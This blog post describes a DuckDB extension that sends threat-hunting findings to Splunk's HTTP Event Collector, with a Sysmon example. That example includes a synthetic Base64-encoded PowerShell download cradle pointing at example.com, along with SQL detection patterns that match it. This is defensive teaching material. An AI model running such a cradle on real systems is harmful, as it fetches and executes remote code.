# From DuckDB to Splunk in One COPY: Writing a DuckDB Extension for the HTTP Event Collector

At the Blue Team Village (307c) we gave a talk on threat hunting with DuckDB:
raw logs to Parquet, `LIKE` against full-text search, LLM calls inside SQL,
CloudTrail read straight from S3. The last step of every demo was the same.
The hunt ran locally, and only the findings went to Splunk, where the rest of
the team already works.

That last step was the weakest part of the talk. It was a SQL macro that
turned a table into HEC events, a `COPY` to a JSON file, and a shell script
that cut the file into batches and posted them with `curl`. It worked, but it
took three tools to do one thing, and it needed a different script on
Windows.

So I wrote the step as a DuckDB extension. This note is about what it does,
and about the four things I only learned by running it against a real
Splunk.

## What it looks like

```sql
LOAD splunk_hec;

CREATE SECRET hec (
    TYPE splunk_hec,
    TOKEN '00000000-0000-0000-0000-000000000000',
    SCOPE 'https://splunk.example.com:8088'
);

COPY findings TO 'https://splunk.example.com:8088'
    (FORMAT splunk_hec, INDEX 'threat_hunting', SOURCETYPE 'duckdb:hunting', HOST_COLUMN 'host');
```

Each row becomes one event for the
[HTTP Event Collector](https://docs.splunk.com/Documentation/Splunk/latest/Data/UsetheHTTPEventCollector).
The row goes inside `event`, the time comes from a timestamp column, and the
rows are sent in batches from several threads. `COPY` is the natural verb
here: DuckDB already uses it to write Parquet, CSV and JSON, and an extension
can register its own format for it.

The token lives in a DuckDB secret, matched by the URL. It is never part of
the query, so it does not end up in the shell history, in a query log or in
a screenshot of the terminal. `duckdb_secrets()` shows it as `redacted`.

## A Windows example: an encoded PowerShell command, from Sysmon to Splunk

The case: a user opens an invoice attachment, Word starts PowerShell with a
Base64-encoded command, and the command downloads and runs a script. Sysmon
records it as a process-creation event (ID 1). The evidence arrives as
Sysmon events exported to JSON, one per line, the way tools such as
`evtx_dump` or `Get-WinEvent | ConvertTo-Json` write them:

```json
{"EventID": 1, "UtcTime": "2026-12-05 10:00:44.871", "Computer": "WS-014.corp.example", "User": "CORP\\ana.souza", "ProcessId": 7512, "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "CommandLine": "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AZQB4AGEAbQBwAGwAZQAuAGMAbwBtAC8AdQBwAGQAYQB0AGUALgBwAHMAMQAnACkA", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", ...}
```

The sample has seven events from four machines
([sysmon_eid1.json](samples/duckdb-splunk-hec/sysmon_eid1.json), and the
hunt in [hunt.sql](samples/duckdb-splunk-hec/hunt.sql)). Two of them run
PowerShell with an encoded command. One is the attack. The other is a
management agent on `SRV-MGMT01` that encodes a harmless
`Get-CimInstance` query, which is common in real fleets and the reason
"PowerShell with `-enc`" alone is a noisy rule. The hunt has to decode the
command and look at what it does.

PowerShell encodes the command as UTF-16LE before Base64. DuckDB has no
UTF-16 decoder, but for ASCII text every second byte is a zero, so dropping
the zeros after `from_base64` gives the text back:

```sql
-- 1. read the Sysmon process-creation events exported as JSON
CREATE TABLE eid1 AS FROM read_json('sysmon_eid1.json');

-- 2. PowerShell launched with an encoded command: decode the UTF-16LE Base64
CREATE TABLE findings AS
SELECT UtcTime AS ts,
       split_part(Computer, '.', 1) AS host,
       "User" AS user_name,
       parse_filename(ParentImage) AS parent,
       replace(decode(from_base64(regexp_extract(CommandLine, '-(?:e|enc|encodedcommand)\s+([A-Za-z0-9+/=]+)', 1, 'i'))), chr(0), '') AS decoded,
       CommandLine AS command_line,
       'INC-2026-011' AS investigation
FROM eid1
WHERE EventID = 1
  AND Image ILIKE '%\powershell.exe'
  AND regexp_matches(CommandLine, '\s-(e|enc|encodedcommand)\s', 'i')
  AND (decoded ILIKE '%downloadstring%' OR decoded ILIKE '%iex%' OR parent IN ('WINWORD.EXE', 'EXCEL.EXE'));
```

Of the seven events, one is left: PowerShell started by `WINWORD.EXE` on
`WS-014`, whose command decodes to a download cradle. The management agent's
command decodes to a WMI query and drops out. Then one `COPY` sends the
finding to Splunk.

The whole session, in a terminal. The token lives in a persistent secret
created earlier, so the session shows it only as `redacted`:

![DuckDB session: the secrets with the token redacted, the hunt over the Sysmon events, the decoded PowerShell command, and the COPY that sends the finding to Splunk](images/duckdb-splunk-hec-terminal.png)

And the finding in Splunk, a few seconds later:

![Splunk search for the investigation: one event from host WS-014, sourcetype sysmon:hunt, with the encoded command line, the decoded download cradle, the parent WINWORD.EXE and the user extracted as fields](images/duckdb-splunk-hec-splunk.png)

A few details in that screen are the extension at work:

- `_time` is `10:00:44.871` on 5 December, the moment PowerShell started,
  taken from the `ts` column. The finding sits on the timeline next to the
  original telemetry, not at the time it was sent.
- `host` is `WS-014`, from `HOST_COLUMN 'host'`, so the finding can be joined
  with everything else Splunk has for that machine.
- `command_line`, `decoded`, `parent` and `user_name` are already fields,
  because the event is JSON. The Base64 and the decoded text travel together,
  so whoever opens the event sees both the evidence and what it means.
- `investigation` groups the event with the rest of the case.

Before sending anything, the same `COPY` can point at a file instead of a
URL. Splunk receives exactly what is written there, one event per line, and
the file can be carried to a network where Splunk is reachable and sent with
`curl --data-binary @file.json`.

## Four things a real Splunk taught me

The SQL tests passed on the first complete build. Every one of the problems
below showed up only when the extension talked to a real Splunk (a Splunk
10.6 container) or ran in the official build pipeline.

**1. A column name can collide with Splunk's own fields.** My first version
put the whole row inside `event`, including the `host` column that was also
used as the event host. Splunk extracted `host` again from the JSON, and every
search came back with `WS-014` twice in each row: a multivalued host.
The column named in `HOST_COLUMN` is now used only for the event host and
left out of the body. Nothing is lost, because its value is the host.

**2. Some option names are already taken.** I called the batch option
`BATCH_SIZE`. The tests showed that `BATCH_SIZE 0` was accepted without an
error, which made no sense until I read DuckDB's binder: `BATCH_SIZE` is a
reserved `COPY` option, an alias of `ROW_GROUP_SIZE` for Parquet. DuckDB
consumed it before the extension ever saw it. The option is now
`EVENTS_PER_REQUEST`.

**3. The certificate must be checked, whatever the HTTP client does.** The
requests go through DuckDB's HTTP layer, from the `httpfs` extension, so
proxies, timeouts and `ca_cert_file` follow the user's settings and the
extension has no TLS code of its own. But `httpfs` has two HTTP clients, and
one of them does not verify certificates unless told to. For a request that
carries a credential, that is not acceptable, so the extension asks DuckDB to
require verification on every request. The end-to-end test checks that a
self-signed certificate is refused. In a lab with a self-signed certificate,
the check is turned off for that one URL with DuckDB's own `http` secret,
`CREATE SECRET (TYPE http, VERIFY_SSL false, SCOPE '...')`, or better, kept on
with `SET ca_cert_file`.

My first attempt at that opt-out set the TLS flags on the request parameters
after `httpfs` had built them. It failed with "HTTP transport parameters
changed after their reuse domain was captured": `httpfs` groups connections
by their TLS settings to reuse them, and changing the settings afterwards
would mix the groups. Using the public call that requires verification, and
leaving the opt-out to the standard `http` secret, keeps the extension inside
the rules of that cache.

**4. Not every error can be retried.** A `POST` to the HEC is not
idempotent: if the connection drops after Splunk indexed the batch, sending
it again duplicates the events. So the extension retries only when Splunk
says, in its answer, that it did not take the batch: HTTP 429 and 503 ("server
is busy"). Any other error stops the `COPY` with Splunk's own message and the
number of events already accepted:

```
IO Error: Splunk HEC at https://splunk.example.com:8088/services/collector/event did not accept a batch of 1 events (HTTP 403: {"text":"Invalid token","code":4}). Events accepted before the failure: 0
```

## How it was tested

The extension is built with DuckDB's
[extension template](https://github.com/duckdb/extension-template) for
version 2.0.1. Two kinds of tests run on it:

- **SQL tests**, run by `make test` and by the CI on every push: the events
  written to a file, every option, escaping of quotes, backslashes, control
  characters and accents, `NaN` and infinity written as `null`, values of the
  `JSON` type embedded as they are, nested `STRUCT`, `LIST` and `MAP`, the
  errors, and the token redacted in `duckdb_secrets()`.
- **An end-to-end test** (`test/hec/run_e2e.sh`) against a real Splunk. It
  sends 2,500 rows from 4 threads in batches of 100 and then asks Splunk's
  search API what arrived:

```
ok   COPY of 2500 rows finished without errors
ok   Splunk has 2500 events, no loss and no duplicates
ok   fields extracted (hipotese=H1: 834)
ok   host taken from HOST_COLUMN (WS-3: 500)
ok   _time comes from ts (2026-12-05 10:00:42 UTC)
ok   wrong token: HTTP 403: {"text":"Invalid token","code":4}). Events accepted before the failure: 0
ok   self-signed certificate refused with VERIFY_SSL on
all end-to-end checks passed (run_id=e2e-1797939777)
```

## Limits

- **Partial failures leave events behind.** Batches already accepted stay in
  Splunk, and because batches run in parallel they are not always the first
  rows of the query. An investigation id column makes them easy to find and
  delete before sending again.
- **No indexer acknowledgment.** A `CHANNEL` in the secret is sent as the
  `X-Splunk-Request-Channel` header that tokens with acknowledgment ask for,
  but the extension does not poll `/services/collector/ack` to confirm the
  events were indexed. I have not tested it against such a token.
- **It sends events, not metrics.** The `/services/collector/raw` endpoint
  and metric events are not covered.

## Getting it

The source, the tests and the full option list are on GitHub:
[debugactiveprocess/duckdb-splunk-extension](https://github.com/debugactiveprocess/duckdb-splunk-extension).
The extension has been submitted to the
[DuckDB community extensions](https://duckdb.org/community_extensions/)
repository. Once it is listed, installing it is one line:

```sql
INSTALL splunk_hec FROM community;
```

## References

- **Splunk HTTP Event Collector**: [https://docs.splunk.com/Documentation/Splunk/latest/Data/UsetheHTTPEventCollector](https://docs.splunk.com/Documentation/Splunk/latest/Data/UsetheHTTPEventCollector)
- **DuckDB extension template**: [https://github.com/duckdb/extension-template](https://github.com/duckdb/extension-template)
- **DuckDB community extensions**: [https://duckdb.org/community_extensions/](https://duckdb.org/community_extensions/)
- **DuckDB secrets manager**: [https://duckdb.org/docs/stable/configuration/secrets_manager](https://duckdb.org/docs/stable/configuration/secrets_manager)
- **The talk: Threat Hunting com DuckDB**: [https://github.com/debugactiveprocess/threat-hunting-duckdb](https://github.com/debugactiveprocess/threat-hunting-duckdb)
- **Previous note: Using DuckDB for CTI and DFIR Investigations**: [Using-DuckDB-for-CTI-and-DFIR-Investigations.md](Using-DuckDB-for-CTI-and-DFIR-Investigations.md)

*(The Sysmon events, machines and users in this note are synthetic, made for
the example; the address in the PowerShell command is the reserved
`example.com`. The terminal and Splunk screenshots are real, from a DuckDB
2.0.1 build and a local Splunk 10.6 test instance.)*
